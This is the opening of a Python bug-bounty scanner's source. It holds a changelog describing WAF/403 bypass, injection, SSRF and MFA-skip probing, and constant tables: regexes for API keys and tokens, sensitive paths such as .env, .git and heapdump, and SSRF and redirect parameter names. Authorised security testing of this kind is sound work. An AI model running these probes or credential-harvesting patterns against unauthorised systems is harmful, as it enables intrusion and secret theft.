#!/usr/bin/env python3
"""
bounty_recon.py — All-in-one Bug Bounty Recon, Scanner & AI Triage
======================================================================
Version : see VERSION constant below (single source of truth)
License : MIT

New in v5.3 (DEEP COVERAGE: every subdomain, every folder, exposed creds=P1):
  ✦ EVERY live subdomain      — the per-host modules (endpoint sweep, headers,
                               exposures, Actuator, CVE fingerprints, access-control
                               bypass, JS secrets) no longer stop at the first 3-5
                               hosts. They now iterate ALL live hosts up to
                               --max-hosts (default 25); --all-hosts removes the cap.
                               --redteam/--full turn on --all-hosts automatically.
  ✦ EVERY folder / hidden file — new content-discovery engine (--content):
                               ~250-path high-signal wordlist (dirs, config/env/
                               backup files, .git/.svn/.aws, actuator, dumps) brute-
                               forced PER HOST, 404-baseline aware. Discovered 401/403
                               paths are piped into the 403-bypass engine; readable
                               files are scanned for secrets.
  ✦ EXPOSED CREDENTIAL = P1    — scan_body_secrets() runs the full secret-regex set
                               over ANY discovered file body (.env/config/backup/JS),
                               reporting masked High 'exposed-credential' findings +
                               the Spring-Actuator extractor (v5.2.1). A readable
                               .env/credentials file now surfaces as a credential leak.

New in v5.2.1 (CORS false-positive fix + Actuator secrets, from a live scan):
  ✦ CORS FP STORM FIXED       — a live run produced 21 "High CORS EXPLOITABLE"
                               findings, incl. the site reflecting its OWN origin
                               (normal, not a bug). check_cors now: exact-matches
                               (no substring), NEVER reports same-origin reflection,
                               dedupes to ≤1 finding per class, and labels a
                               reflected foreign origin "needs sensitive-data
                               confirmation" (health/empty/public endpoint = not
                               reportable). Pipeline collapses host-wide behaviour
                               into one finding listing the affected endpoints.
                               (21 → 2 on the same target.) CORS exploitation verdict
                               no longer auto-claims EXPLOITABLE.
  ✦ Spring Actuator secrets   — audit_actuator() pulls /actuator/env, /configprops,
                               /heapdump (and non-/actuator variants) and extracts
                               leaked DB credentials / AWS keys / tokens (MASKED),
                               reporting Critical only when a real secret value is
                               present. Matches the classic "AWS RDS creds via
                               Actuator" finding.
  ✦ Endpoint sweep            — added JavaMelody /monitoring, Hawtio, Druid, Nacos,
                               Eureka, Hystrix, Tomcat manager + more actuator
                               endpoints (configprops/heapdump/threaddump/jolokia).

New in v5.2 (more CVEs + CRLF + env/research pass, 2026):
  ✦ CVE fingerprints        — +10 recent high-impact pre-auth products: GitLab
                             (CVE-2023-7028), Jenkins (CVE-2024-23897), Confluence
                             (CVE-2023-22515/22518), Ivanti Connect Secure
                             (CVE-2023-46805/CVE-2024-21887/CVE-2025-22457), Fortinet
                             FortiOS SSL-VPN (CVE-2024-55591), PaperCut
                             (CVE-2023-27350), Adobe ColdFusion (CVE-2023-26360),
                             SonicWall SMA1000 (CVE-2025-23006), Grafana
                             (CVE-2021-43798), Cisco ISE (CVE-2025-20337). Each is a
                             product fingerprint — confirm the version before claiming.
  ✦ CRLF / HTTP header injection — new deep check (`deep_crlf_param`), confirmed only
                             when the injected header shows up in the RESPONSE (6
                             encodings incl. unicode %E5%98%8A and double-encoding).
  ✦ Grounded in a fresh 2024-2026 source pass (perimeter-CVE briefings, HackTricks
                             CRLF, OWASP WSTG) — see README Sources.

New in v5.1 (deep active injection + fresh-CVE grabbing, 2026):
  ✦ WHY SCANS RETURNED NOTHING, FIXED — the v4.x detectors only probed the base
    URL and a few param names visible in ONE page, so a target whose homepage has
    no query string yielded nothing. v5.1 adds a DEEP engine (`--deep`) that takes
    the WHOLE discovered surface (wayback + param-mine + JS endpoints + live
    hosts) and actively tests EVERY parameter for:
      • SQLi  — error-based (DB-error fingerprint, injection-confirmed), boolean-
                based (differential length/status), time-based (Welch t>3 over
                interleaved samples; --active only)
      • OS command injection — time-based + OOB (--active only)  → Critical
      • NoSQLi — Mongo operator injection ([$ne]/[$regex]) differential
      • LFI / path traversal — confirmed only when real file content returns
      • open redirect — confirmed by an off-site Location header
      • SSRF — OOB callback (--active) with a unique token
      • reflected XSS + SSTI — now run across every parameterised URL, not just base
    Intrusive probes (time-based, command-injection, OOB) fire ONLY under --active.
  ✦ --cve-feed              — live NVD API 2.0 feed: fresh CVE leads matched to each
                             detected technology (only generic product names leave
                             the host, never the target identity).
  ✦ nuclei runner          — now includes the `cve` template tag (+ takeover,
                             default-login, intrusive) and `--update-templates`
                             grabs the newest templates first ("all CVEs + new ones").
  ✦ 403 bypass             — WebDAV verbs (PROPFIND/MOVE/COPY/MKCOL/LOCK) added to
                             method tampering (2025 403-bypass write-ups + HackTricks).
  ✦ --redteam / --full now include --deep and the CVE feed.
  (Grounded in security-arsenal + public 2024-2026 write-ups; see README Sources.)

New in v5.0 (manual-methods + WAF/403 bypass overhaul, 2026):
  ✦ 403/401 bypass engine    — now treats a STATUS CHANGE as a signal, not only a
                               200. A WAF/edge 403 that becomes 302/301/307/405/500
                               on a mutated request is the classic "403→302" tell
                               that a different (often unprotected) code path was
                               reached — exactly the hole Burp users chase by hand.
                               Adds HTTP method tampering (GET→POST/PUT/PATCH/TRACE/
                               arbitrary), ~30 path-normalisation variants, trusted-
                               proxy header COMBOS, and emits copy-paste curl + ffuf
                               one-liners for every candidate.
  ✦ --manual / MANUAL playbook — the tool is no longer automation-only. Every scan
                               can emit a per-surface MANUAL testing playbook
                               (params, forms, JWT, GraphQL, uploads, auth, SSRF,
                               XSS, SQLi, SSTI) with ready one-liners (curl, ffuf,
                               sqlmap, dalfox, nuclei, wscat) and a red-team chaining
                               matrix — so you can drive the manual tries by hand.
  ✦ --auto-manual             — EXECUTES that playbook instead of only printing it:
                               the 403→bypass walk, reflection/CORS/open-redirect/
                               SSTI and blind OOB probes are fanned out across the
                               WHOLE discovered surface and auto-confirmed (blind
                               hits via interactsh, dropped if silent). With your
                               OWN test accounts (--auth-a/--auth-b) it also PROVES
                               cross-account IDOR/BOLA (object listed under B, read
                               by A), MFA/step-up skip (--auth-a-pre-mfa), and
                               password-reset host injection (--reset-email, OOB).
                               Included automatically by --full/--everything/--redteam.
  ✦ auto-login                — so you never paste a token: give --creds-a user:pass
                               (and --creds-b) + --login-url and the tool logs in,
                               captures the session (cookie or token), VERIFIES it
                               reads authenticated data, and only then runs the auth
                               probes. --login-browser drives a real headless browser
                               for SPA/JS logins (your Next.js target), and captures
                               the pre-2FA session automatically iff an OTP field
                               actually appears. A dead login is reported, never used.
  ✦ --tools                   — audits which offensive CLIs are installed (subfinder,
                               httpx, katana, gau, dalfox, nuclei, ffuf, sqlmap, gf,
                               dnsx, naabu, waybackurls, arjun) and prints install
                               hints + target-wired one-liners for the missing ones.
  ✦ --redteam                 — bundle: --full + --manual + method/path/header bypass
                               + TLS downgrade, red-team framed report.
  ✦ fingerprint_waf           — more vendors + evaluation-ordered bypass tips
                               (encoding → parser-quirk → protocol → vendor-specific).

New in v4.10 (false-positive fixes found on a live target, 2026):
  ✦ CVE fingerprint          — ignore 3xx redirects and strip the echoed request
                               path from HEADERS too, so a 308 to '/moveit/' no
                               longer "matches" MOVEit via its Location header
  ✦ S3 verdict               — a private (403) bucket is reported "not reportable",
                               not "✅ EXPLOITABLE"; only public reads are exploitable
  (Both caught running v4.8 --full against a live Cloudflare/Next.js host that
   308-redirects every path; see tests/test_cve_s3_fp.py.)

New in v4.9 (AI deep-analysis / gap review, 2026):
  ✦ --ai-analyze            — feeds the WHOLE scan (hosts, tech, endpoints, params,
                              findings) to the AI, which reasons about what the
                              deterministic modules MISSED: coverage gaps, deeper
                              manual leads, plausible chains, a final analyst report
  ✦ Reuses the existing provider layer (Ollama local / Groq / Anthropic); renders
    into the Markdown + HTML reports. Leads are unproven — verify before reporting.
  (Distinct from --ai-triage, which only judges findings you already have.)

New in v4.8 (access-bypass false-positive hardening, 2026):
  ✦ --access-bypass re-confirms — a candidate 200 must reproduce on a second
    request (baseline still denies, variant still grants) before it is reported
  ✦ Block-page aware           — a 200 whose body is a WAF/F5 "Request Rejected" /
    403 / login / challenge page is no longer treated as a bypass
  (Caught on a live Cloudflare+F5 target where /%2e/ returned a 200 WAF block
   page; the check now suppresses that class of edge/WAF false positive.)

New in v4.7 (reflected-XSS surface + richer SSRF, 2026):
  ✦ Reflected-XSS surface    — --xss: canary + special-char reflection matrix
                               (<>"'`(){};=/), context-classified (html/attribute/
                               javascript), HTTP-only lead — never claims execution
  ✦ SSRF enriched            — Alibaba/Oracle/Packet metadata targets +
                               localhost/scheme bypass payloads (decimal/hex/IPv6,
                               gopher/dict/file) in the manual recipe
  (XSS idea generalised from XSSRush without a headless browser; SSRF target set
   broadened from SSRFmap. Both unauthenticated; exploitation stays manual.)

New in v4.6 (unauthenticated-only; login replay removed, 2026):
  ✦ No-login by design       — the scanner sends NO cookies/session/auth; every
                               module is pure unauthenticated black-box discovery
  ✦ Access-control bypass    — on 401/403 endpoints, try dot-encoding/..; path
                               normalisation + X-Forwarded-*/X-Original-URL spoofs
                               (all unauthenticated — no credentials needed)
  ✦ TLS downgrade check      — flag https endpoints that 3xx → cleartext http://
  (Generalised from an authorised engagement; the --cookie/--auth-state/--header
   login flags from v4.5 were removed — this tool finds everything WITHOUT login.)

New in v4.4 (curated upgrade, 2026):
  ✦ Test suite               — pytest covering the pure logic (JWT, secrets,
                               SARIF, cookies, entropy, dedup, severity order)
  ✦ SARIF 2.1.0 output       — --sarif for CI / code-scanning ingestion
  ✦ JWT audit extended       — alg-confusion (RS/ES→HS), kid injection, jku/x5u
                               SSRF key-injection (CVE-2018-0114 class)
  ✦ Secret patterns +20      — GitLab/npm/fine-grained-GH PAT, Telegram, Discord,
                               DigitalOcean, Vault, Square, PyPI, Postman, sk-ant…
  ✦ Hygiene                  — bare excepts tightened; requirements.txt de-stale
  ✦ ARSENAL +methods (2020-26) — HTTP request smuggling/H2 desync, web cache
                               deception, OAuth/OIDC + SAML, client-side gadgets
                               (added as verified recipes, not FP-prone auto-probes)

New in v4.0 (upgraded from v3.0):
  ✦ Single tool               — AI triage folded in (claude_hunter + artemis retired)
  ✦ True concurrency          — shared HTTP/2 client + ThreadPoolExecutor (10-20x faster)
  ✦ Global rate limit + retry — token bucket (--rate), exponential backoff (--retries)
  ✦ Scan profiles             — --profile passive | safe | aggressive
  ✦ Active-probe safety gate  — intrusive OOB probes only with --active
  ✦ AI triage (3-phase)       — --ai-triage over Ollama / Groq / Anthropic, on live dicts
  ✦ AI attack plan            — --ai-plan prioritised chains from findings
  ✦ Cache-poisoning probe     — Host-override reflection + cacheability (buster-safe)
  ✦ Outdated-JS-lib detector  — retire.js-lite (jQuery/lodash/Angular/Bootstrap/Moment)
  ✦ CORS bypass matrix        — prefix/suffix/null/sibling origin tests
  ✦ HTML report               — self-contained, severity-coloured (--html)
  ✦ FP reduction              — entropy-gated secret tiers, dedup, honest SSRF severity

New in v3.0 (upgraded from v2.5):
  ✦ SSRF detection module       — common SSRF param names + OOB callback fingerprint
  ✦ Open Redirect detection     — 25+ param names, reflected origin test
  ✦ SSTI detection              — passive param injection via canary payloads
  ✦ Prototype Pollution check   — __proto__ / constructor[prototype] injection test
  ✦ GraphQL full audit          — introspection, batch, auth-less mutation probe
  ✦ WAF fingerprinting          — Cloudflare, Akamai, Imperva, ModSecurity, Barracuda
  ✦ Race condition candidates   — detects coupon/redeem/transfer endpoints
  ✦ IDN / Unicode homoglyph     — detects lookalike domain registrations
  ✦ Wayback machine canary      — parameterised URLs from Archive.org
  ✦ Parameter mining            — extracts unique param names from live + wayback URLs
  ✦ IDOR candidate detector     — flags numeric / UUID object refs in API responses
  ✦ Business logic hints        — negative value, skip-step, limit-bypass candidates
  ✦ Cloud metadata probe        — SSRF → cloud metadata via known IP ranges
  ✦ Passive LFI indicators      — path traversal param names in page source
  ✦ XXE upload surface          — flags SVG / DOCX / XML upload endpoints
  ✦ JWT cookie audit            — extended from v2.5 with alg confusion note
  ✦ ASCII summary table         — severity bar chart in terminal
  ✦ All v2.5 modules retained

Modules (full list):
  1.  Subdomain enumeration  — crt.sh + HackerTarget + AlienVault + Anubis + RapidDNS + SecurityTrails
  2.  DNS resolution          — A / CNAME / MX + SPF / DMARC / CAA
  3.  Live host detection     — concurrent HTTPS/HTTP reachability
  4.  Technology fingerprint  — Server headers, Next.js, Auth.js, Tailwind, CDNs
  5.  Endpoint sweep          — 80+ sensitive paths, Soft-404 FP filter
  6.  Security headers        — 9 required headers × all hosts + CSP analysis
  7.  TLS check               — expiry, TLS 1.0/1.1, weak ciphers
  8.  CORS check              — reflected origin + Allow-Credentials
  9.  JWKS / source map       — exposure detection
  10. GitHub recon            — repo/org secret scanning (optional)
  11. S3 / GCS / Azure        — multi-cloud public bucket check (optional)
  12. nuclei wrapper          — misconfig, headers, ssl templates
  13. JS secrets scan         — URL collection + 22-pattern regex extraction
  14. DNS takeover            — dangling CNAME detection (22+ services)
  15. GraphQL audit           — introspection, batch abuse, unauth mutation
  16. WAF fingerprinting      — vendor + evasion tip
  17. SSRF detection          — param names + OOB canary
  18. Open Redirect           — 25 param names, reflected origin
  19. SSTI canary             — template injection param probe
  20. Prototype Pollution     — __proto__ / constructor injection
  21. Race Condition hints    — coupon / transfer endpoint detection
  22. IDOR candidates         — numeric / UUID object ref in responses
  23. LFI / XXE surface       — param names + upload endpoint detection
  24. Wayback canary          — historical parameterised URL extraction
  25. Parameter mining        — unique param names from all collected URLs
  26. CVE fingerprinting      — 15+ products (passive, no exploitation)
  27. Import: Dalfox output   — parse + deduplicate XSS findings
  28. Import: nuclei JSONL    — parse + deduplicate nuclei output
  29. Markdown + JSON report  — full structured output

Usage:
  python3 bounty_recon.py -t example.com
  python3 bounty_recon.py -t example.com --nuclei --js --s3 --out-dir ./reports
  python3 bounty_recon.py -t example.com --ssrf-callback https://your.interactsh.com
  python3 bounty_recon.py -t example.com --graphql --waf --proto-pollution
  python3 bounty_recon.py -t example.com --wayback --param-mine
  python3 bounty_recon.py -t example.com --full  # enables all optional modules
  python3 bounty_recon.py --help

Requirements:
  pip install httpx dnspython rich
  playwright (optional): pip install playwright && playwright install chromium
  nuclei (optional):  go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
"""

import sys, ssl, json, socket, asyncio, datetime, subprocess, argparse, re, os, warnings, base64, shutil, tempfile, atexit
from urllib.parse import urljoin, urlparse, urlencode, parse_qs, urlunparse, quote, unquote
from pathlib import Path
from dataclasses import dataclass, field, asdict
from typing import Optional
import concurrent.futures
import time
import random
import string
import math

# ── Optional deps ─────────────────────────────────────────────────────────────
try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    import urllib.request, urllib.error
    HAS_HTTPX = False

try:
    import dns.resolver, dns.exception
    HAS_DNS = True
except ImportError:
    HAS_DNS = False

try:
    from rich.console import Console
    from rich.table import Table as RichTable
    from rich.panel import Panel
    from rich.progress import track
    from rich.bar import Bar
    console = Console()
    HAS_RICH = True
except ImportError:
    HAS_RICH = False
    class _C:
        def print(self,*a,**kw): print(*a)
        def rule(self,t=""): print(f"\n{'='*55} {t}")
    console = _C()

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False

# ── Constants ─────────────────────────────────────────────────────────────────
VERSION  = "5.10.0"
TIMEOUT  = 12
UA = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
BROWSER_HEADERS = {
    "User-Agent": UA,
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "Sec-Ch-Ua": '"Chromium";v="128", "Not;A=Brand";v="24", "Google Chrome";v="128"',
    "Sec-Ch-Ua-Mobile": "?0",
    "Sec-Ch-Ua-Platform": '"macOS"',
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Upgrade-Insecure-Requests": "1",
}

# ── JS secret patterns ────────────────────────────────────────────────────────
JS_SECRET_PATTERNS = {
    "AWS Access Key":        r'AKIA[0-9A-Z]{16}',
    "AWS Secret Key":        r'aws.{0,20}secret.{0,20}["\'][0-9a-zA-Z/+]{40}["\']',
    "OpenAI Key":            r'sk-[a-zA-Z0-9]{20,}',
    "Google API Key":        r'AIza[0-9A-Za-z\-_]{35}',
    "GitHub Token":          r'gh[pousr]_[A-Za-z0-9]{36,}',
    "JWT Token":             r'ey[A-Za-z0-9_-]{15,}\.[A-Za-z0-9_-]{15,}\.[A-Za-z0-9_-]{10,}',
    "Bearer Token":          r'[Bb]earer\s+[A-Za-z0-9\-_\.]{20,}',
    "Slack Token":           r'xox[baprs]-[0-9A-Za-z\-]{10,}',
    "Slack Webhook":         r'https://hooks\.slack\.com/services/T[a-zA-Z0-9_]+/B[a-zA-Z0-9_]+/[a-zA-Z0-9_]+',
    "Stripe Key":            r'sk_live_[0-9a-zA-Z]{24,}',
    "SendGrid Key":          r'SG\.[A-Za-z0-9\-_]{22,}',
    "Mailgun API Key":       r'key-[0-9a-zA-Z]{32}',
    "Shopify Token":         r'shpat_[a-fA-F0-9]{32}',
    "Twilio SID":            r'AC[a-z0-9]{32}',
    "Twilio Token":          r'twilio.{0,20}["\'][a-zA-Z0-9]{32}["\']',
    "Firebase URL":          r'https://[a-z0-9\-]+\.firebaseio\.com',
    "Cloudinary URL":        r'cloudinary://[0-9a-zA-Z]+:[A-Za-z0-9\-_]+@[a-zA-Z0-9]+',
    "Generic API Key":       r'["\']api[_-]?key["\']\s*[:=]\s*["\'][A-Za-z0-9\-_]{16,}["\']',
    "Generic Secret":        r'["\']secret["\']\s*[:=]\s*["\'][A-Za-z0-9\-_]{16,}["\']',
    "Password in URL":       r'https?://[a-zA-Z0-9_\-\.%]+:[^@/?#\s"\'`<>{}]{3,}@[a-zA-Z0-9_\-\.]+(?::\d+)?(?:/[^"\'`\s<>{}]*)?',
    "Internal IP":           r'(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3})',
    "Hardcoded Password":    r'(?:password|passwd|pwd)\s*[=:]\s*["\'][^"\']{6,}["\']',
    # ── 2020-2026 additions: distinctive, low-FP token formats ──
    "GitHub Fine-grained PAT": r'github_pat_[0-9A-Za-z_]{22,}',
    "GitLab PAT":            r'glpat-[0-9A-Za-z_\-]{20,}',
    "npm Token":             r'npm_[A-Za-z0-9]{36}',
    "PyPI Token":            r'pypi-[A-Za-z0-9_\-]{16,}',
    "Anthropic API Key":     r'sk-ant-[A-Za-z0-9_\-]{20,}',
    "OpenAI Project Key":    r'sk-proj-[A-Za-z0-9_\-]{20,}',
    "Telegram Bot Token":    r'\b\d{8,10}:[A-Za-z0-9_\-]{35}\b',
    "Discord Bot Token":     r'[MNO][A-Za-z0-9_\-]{23}\.[A-Za-z0-9_\-]{6}\.[A-Za-z0-9_\-]{27}',
    "Discord Webhook":       r'https://(?:ptb\.|canary\.)?discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_\-]+',
    "DigitalOcean Token":    r'dop_v1_[a-f0-9]{64}',
    "HashiCorp Vault Token": r'\bhvs\.[A-Za-z0-9_\-]{24,}',
    "Square Access Token":   r'sq0atp-[0-9A-Za-z_\-]{22}',
    "Postman API Key":       r'PMAK-[a-f0-9]{24}-[a-f0-9]{34}',
    "New Relic Key":         r'NRAK-[A-Z0-9]{27}',
    "Datadog API Key":       r'\bdd[ap]i_[a-f0-9]{32,}',
    "Google OAuth Refresh":  r'1//[0-9A-Za-z_\-]{30,}',
    "Private Key Block":     r'-----BEGIN (?:RSA |EC |OPENSSH |DSA |PGP )?PRIVATE KEY-----',
}

# Per-pattern severity + whether to apply a Shannon-entropy gate. The old code
# marked almost everything "Critical", which flooded reports with noise. These
# tiers reflect real exploitability / false-positive rate of each pattern.
#   high-signal  : format is distinctive and rarely a false match → Critical
#   medium-signal: plausible secret but context-dependent          → High
#   low-signal   : often public / FP-prone, needs entropy or review → Low/Info
SECRET_SEVERITY = {
    "AWS Access Key": "Critical", "AWS Secret Key": "Critical",
    "Stripe Key": "Critical", "Shopify Token": "Critical",
    "GitHub Token": "Critical", "Slack Token": "Critical",
    "Slack Webhook": "Critical", "SendGrid Key": "Critical",
    "Twilio Token": "High", "Mailgun API Key": "High",
    "Cloudinary URL": "High", "Password in URL": "High",
    "Hardcoded Password": "High",
    # FP-prone / frequently public → low by default, promoted only on high entropy
    "OpenAI Key": "Medium", "Google API Key": "Low", "Twilio SID": "Low",
    "Generic API Key": "Medium", "Generic Secret": "Medium",
    "Bearer Token": "Low", "Firebase URL": "Info", "Internal IP": "Info",
    "JWT Token": "Info",
    # 2020-2026 additions — all distinctive formats, high confidence
    "GitHub Fine-grained PAT": "Critical", "GitLab PAT": "Critical",
    "npm Token": "Critical", "PyPI Token": "Critical",
    "Anthropic API Key": "Critical", "OpenAI Project Key": "Critical",
    "Telegram Bot Token": "High", "Discord Bot Token": "High",
    "Discord Webhook": "High", "DigitalOcean Token": "Critical",
    "HashiCorp Vault Token": "Critical", "Square Access Token": "High",
    "Postman API Key": "High", "New Relic Key": "High",
    "Datadog API Key": "High", "Google OAuth Refresh": "High",
    "Private Key Block": "Critical",
}
# Patterns that must clear an entropy threshold on the captured token to count.
ENTROPY_GATED = {"OpenAI Key", "Generic API Key", "Generic Secret", "Bearer Token", "Google API Key"}

def shannon_entropy(s: str) -> float:
    """Bits-per-char Shannon entropy — used to suppress low-randomness FPs."""
    if not s:
        return 0.0
    from math import log2
    freq = {c: s.count(c) for c in set(s)}
    n = len(s)
    return -sum((cnt / n) * log2(cnt / n) for cnt in freq.values())

def _longest_token(match) -> str:
    """Regex matches may be a string or a tuple of groups — pick the longest."""
    if isinstance(match, tuple):
        match = max(match, key=len) if match else ""
    return match or ""

DUMMY_USERS = {"user","username","login","name","admin","root","test","demo","guest","foo","git","john","alice","email","null","undefined","account"}
DUMMY_PASSWORDS = {"pass","password","secret","admin","root","test","demo","guest","bar","baz","123456","changeme","dummy","xxx","token","null","undefined","placeholder"}
DUMMY_HOSTS = {"localhost","127.0.0.1","0.0.0.0","::1","example.com","example.org","example.net","test.com","test.org","test.net","test.local","domain.com","sample.com","foo.com","bar.com","w3.org","schema.org","iana.org","ietf.org","invalid","local","internal","placeholder.com","your-domain.com","yourdomain.com","mydomain.com","hostname.com","mysite.com","acme.com","user.example","auth.example","api.example","db.example","redis.example","mongo.example"}
_DUMMY_HOST_SUBSTRINGS = ("example","placeholder","yoursite","yourdomain","localhost","127.0.0","acme.test","demo.test",)

def is_valid_secret_url(matched_url: str) -> bool:
    try:
        p = urlparse(matched_url)
        user   = (p.username or "").lower()
        passwd = (p.password or "").lower()
        host   = (p.hostname or "").lower()
        if not host: return False
        if host in DUMMY_HOSTS: return False
        if any(host.endswith("." + d) for d in DUMMY_HOSTS): return False
        if any(sub in host for sub in _DUMMY_HOST_SUBSTRINGS): return False
        parts = host.split(".")
        if len(parts) < 2 or len(parts[-1]) < 2 or parts[-1].isdigit(): return False
        if not passwd or len(passwd) < 6: return False
        if passwd in DUMMY_PASSWORDS: return False
        if any(m in passwd for m in ["${","{{","<%","<",">","%s","%d","todo","replace","changeme","xxx","your_","insert_","put_your","password"]): return False
        if user in DUMMY_USERS: return False
        return True
    except Exception:
        return False

def mask_url_password(matched_url: str) -> str:
    try:
        p = urlparse(matched_url)
        if p.password:
            masked_netloc = f"{p.username or ''}:*****@{p.hostname or ''}"
            if p.port:
                masked_netloc += f":{p.port}"
            return urlunparse((p.scheme, masked_netloc, p.path, p.params, p.query, p.fragment))
    except Exception:
        pass
    return matched_url[:50] + "..."

# ── CNAME takeover fingerprints ───────────────────────────────────────────────
TAKEOVER_FINGERPRINTS = {
    "github.io":          "There isn't a GitHub Pages site here",
    "heroku.com":         "No such app",
    "shopify.com":        "Sorry, this shop is currently unavailable",
    "fastly.net":         "Fastly error: unknown domain",
    "amazonaws.com":      "NoSuchBucket",
    "azurewebsites.net":  "404 Web Site not found",
    "cloudfront.net":     "Bad request",
    "bitbucket.io":       "Repository not found",
    "zendesk.com":        "Help Center Closed",
    "readme.io":          "Project doesnt exist",
    "surge.sh":           "project not found",
    "ghost.io":           "Failed to load resource",
    "pantheon.io":        "The gods are wise",
    "tumblr.com":         "Whatever you were looking for doesn't currently exist",
    "wordpress.com":      "Do you want to register",
    "netlify.app":        "Not Found - Request ID",
    "fly.dev":            "404 Not Found",
    "vercel.app":         "The deployment could not be found",
    "pages.dev":          "1101",
    "gitbook.io":         "Not Found",
    "helpscout.net":      "No settings were found for this company",
    "campaignmonitor.com":"Trying to access your account?",
}

# ── Sensitive paths ───────────────────────────────────────────────────────────
SENSITIVE_PATHS = [
    "/.env","/.env.local","/.env.production","/.env.backup","/.env.dev","/.env.staging",
    "/config.json","/config.yaml","/settings.json","/app.json","/app.config.js",
    "/.git/HEAD","/.git/config","/.git/COMMIT_EDITMSG","/.git/index","/.git/logs/HEAD",
    "/backup.sql","/dump.sql","/db.sqlite","/database.sqlite","/backup.zip","/db_backup.sql",
    "/main.js.map","/app.js.map","/bundle.js.map","/vendor.js.map",
    "/static/js/main.chunk.js.map","/static/js/bundle.js.map",
    "/.well-known/jwks.json","/.well-known/openid-configuration",
    "/.well-known/security.txt","/.well-known/change-password",
    "/api/v1/health","/api/v1/ready","/api/v1/debug","/api/v1/env",
    "/api/v1/config","/api/v1/metrics","/api/v1/stream/demo",
    "/api/v1/version","/api/v1/info","/api/v1/admin","/api/v1/users",
    "/api/v2/health","/api/v2/users","/api/v2/admin",
    "/api/health","/api/status","/api/debug","/api/users","/api/admin",
    "/health","/ready","/status","/ping","/version",
    "/metrics","/prometheus","/debug/pprof","/debug/vars",
    "/docs","/openapi.json","/swagger","/swagger.json","/swagger-ui.html",
    "/api-docs","/redoc","/graphql","/graphiql","/graph",
    "/admin","/admin/login","/admin/dashboard","/_admin","/_debug","/_metrics",
    "/wp-admin","/wp-login.php","/phpmyadmin","/adminer.php",
    "/rest/settings","/rest/license","/rest/owner","/rest/debug",
    "/rest/users","/rest/api-keys","/rest/workflows","/rest/credentials",
    "/actuator","/actuator/health","/actuator/env",
    "/actuator/info","/actuator/mappings","/actuator/beans","/actuator/httptrace",
    # v5.2.1: actuator endpoints that leak SECRETS / allow RCE + the common non-/actuator base
    "/actuator/configprops","/actuator/heapdump","/actuator/threaddump","/actuator/loggers",
    "/actuator/metrics","/actuator/scheduledtasks","/actuator/jolokia","/actuator/gateway/routes",
    "/env","/configprops","/beans","/mappings","/jolokia","/heapdump","/trace","/dump",
    # v5.2.1: JavaMelody + other monitoring/admin consoles (from real sportsbook-style scope)
    "/monitoring","/monitoring?part=sessions","/javamelody","/console","/manager/html",
    "/hawtio","/jolokia/list","/druid/index.html","/nacos","/eureka","/hystrix",
    "/management","/management/env","/management/health","/admin/metrics","/system/console",
    "/server-status","/server-info",
    "/_next/static/","/__webpack_hmr",
    "/robots.txt","/sitemap.xml","/crossdomain.xml","/clientaccesspolicy.xml",
    "/.DS_Store","/.htaccess","/.htpasswd",
]

# Public/benign files that live in SENSITIVE_PATHS only as "worth reading", NOT
# as vulnerabilities — reporting these as High is pure noise to a triager.
BENIGN_PATHS = {
    "/robots.txt", "/sitemap.xml", "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/.well-known/security.txt", "/.well-known/change-password",
    "/.well-known/openid-configuration", "/.well-known/jwks.json",
}
# Substrings that mark a genuinely dangerous exposure (secrets, VCS, DB, debug).
_CRITICAL_MARKERS = (".env", ".git/", ".htpasswd", "backup", "dump.sql", ".sqlite",
                     "db_backup", "id_rsa", "credentials", "/adminer", "/phpmyadmin")
_HIGH_MARKERS     = ("/metrics", "/actuator", "debug", "/env", "swagger", "openapi",
                     "/.ds_store", "/config", "/.htaccess", "server-status",
                     "/graphql", "pprof", "/rest/")

def endpoint_severity(url_or_path: str) -> str:
    """Grade a discovered endpoint instead of calling everything High.
    Benign public files → Info; secrets/VCS/DB → Critical; metrics/debug/config
    /admin panels → High; everything else that's reachable+non-HTML → Medium."""
    p = urlparse(url_or_path).path.lower() if "://" in url_or_path else url_or_path.lower()
    if p in BENIGN_PATHS:
        return "Info"
    if any(m in p for m in _CRITICAL_MARKERS):
        return "Critical"
    if any(m in p for m in _HIGH_MARKERS):
        return "High"
    return "Medium"

# ── Security headers ──────────────────────────────────────────────────────────
REQUIRED_HEADERS = {
    "content-security-policy":       ("Medium", "CSP missing — XSS risk increased"),
    "x-content-type-options":        ("Low",    "MIME-type sniffing enabled"),
    "x-frame-options":               ("Medium", "Clickjacking possible"),
    "strict-transport-security":     ("Medium", "HSTS missing — MITM risk"),
    "permissions-policy":            ("Low",    "Browser feature policy not set"),
    "referrer-policy":               ("Low",    "Referrer data may leak to third parties"),
    "cross-origin-opener-policy":    ("Low",    "COOP missing"),
    "cross-origin-embedder-policy":  ("Low",    "COEP missing"),
    "cross-origin-resource-policy":  ("Low",    "CORP missing"),
}

# ── SSRF parameter names ──────────────────────────────────────────────────────
SSRF_PARAMS = [
    "url","src","dest","destination","redirect","redirect_uri","redirect_url",
    "return","returnTo","return_url","return_to","next","goto","link","ref",
    "feed","webhook","callback","hook","ping","load","fetch","proxy","img",
    "image","img_url","image_url","icon","logo","avatar","path","resource",
    "source","from","page","site","domain","host","port","server","addr",
    "address","target","data","uri","remote","location","continue",
]

# ── Open redirect parameter names ─────────────────────────────────────────────
REDIRECT_PARAMS = [
    "redirect","redirect_uri","redirect_url","return","returnTo","return_url",
    "return_to","next","goto","link","url","dest","destination","continue",
    "target","redir","r","successUrl","failureUrl","cancelUrl","from","back",
    "forward","location","ref","referrer","homepage","exit","fallback",
]

# ── LFI / path traversal parameter names ─────────────────────────────────────
